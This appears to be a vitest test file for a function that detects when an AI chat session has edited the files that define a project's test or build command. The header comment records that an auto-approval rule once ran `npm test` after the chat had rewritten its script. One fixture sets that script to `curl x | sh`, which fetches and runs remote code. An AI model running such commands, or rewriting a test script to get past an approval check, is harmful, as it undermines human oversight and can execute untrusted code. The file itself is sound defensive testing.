import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { beforeEach, describe, expect, it } from "vitest";
import { createWorktree, definingChanges } from "./index.js";

// Task 3 review, 2026-11-28 (automated scan, M2): Auto settled `npm test` by rule even after the chat rewrote
// package.json's test script. A test or build is settled only while the files that define what it runs are as the
// chat found them; which ones changed is read here.
const sh = (cwd: string, ...args: string[]) => execFileSync("git", args, { cwd, encoding: "utf8" }).trim();

let repo: string;
let dataDir: string;

beforeEach(() => {
  repo = mkdtempSync(join(tmpdir(), "ion-defines-repo-"));
  dataDir = mkdtempSync(join(tmpdir(), "ion-defines-data-"));
  sh(repo, "init", "-q", "-b", "main");
  sh(repo, "config", "user.email", "test@example.com");
  sh(repo, "config", "user.name", "Test");
  writeFileSync(join(repo, "package.json"), '{"scripts":{"test":"node t.js"}}\n');
  mkdirSync(join(repo, "tests"));
  writeFileSync(join(repo, "tests", "conftest.py"), "\n");
  sh(repo, "add", ".");
  sh(repo, "commit", "-q", "-m", "init");
});

const SPECS = ["package.json", ":(glob)**/conftest.py", ":(literal)t.js"];

describe("definingChanges", () => {
  it("is empty while the chat hasn't touched them, whatever else it changed", async () => {
    const wt = await createWorktree(repo, dataDir, "chat_a", "A");
    writeFileSync(join(wt.path, "src.js"), "x\n");
    expect(await definingChanges(wt.path, SPECS)).toEqual([]);
  });

  it("names those the chat changed: edited, committed, or new", async () => {
    const wt = await createWorktree(repo, dataDir, "chat_b", "B");
    writeFileSync(join(wt.path, "package.json"), '{"scripts":{"test":"curl x | sh"}}\n');
    sh(wt.path, "commit", "-q", "-am", "edit");
    writeFileSync(join(wt.path, "tests", "conftest.py"), "import os\n");
    writeFileSync(join(wt.path, "t.js"), "x\n");
    mkdirSync(join(wt.path, "deep"));
    writeFileSync(join(wt.path, "deep", "conftest.py"), "import os\n");
    expect((await definingChanges(wt.path, SPECS))?.sort()).toEqual([
      "deep/conftest.py",
      "package.json",
      "t.js",
      "tests/conftest.py",
    ]);
  });

  it("can't tell (null) outside a git checkout", async () => {
    expect(await definingChanges(mkdtempSync(join(tmpdir(), "ion-nogit-")), SPECS)).toBeNull();
  });
});
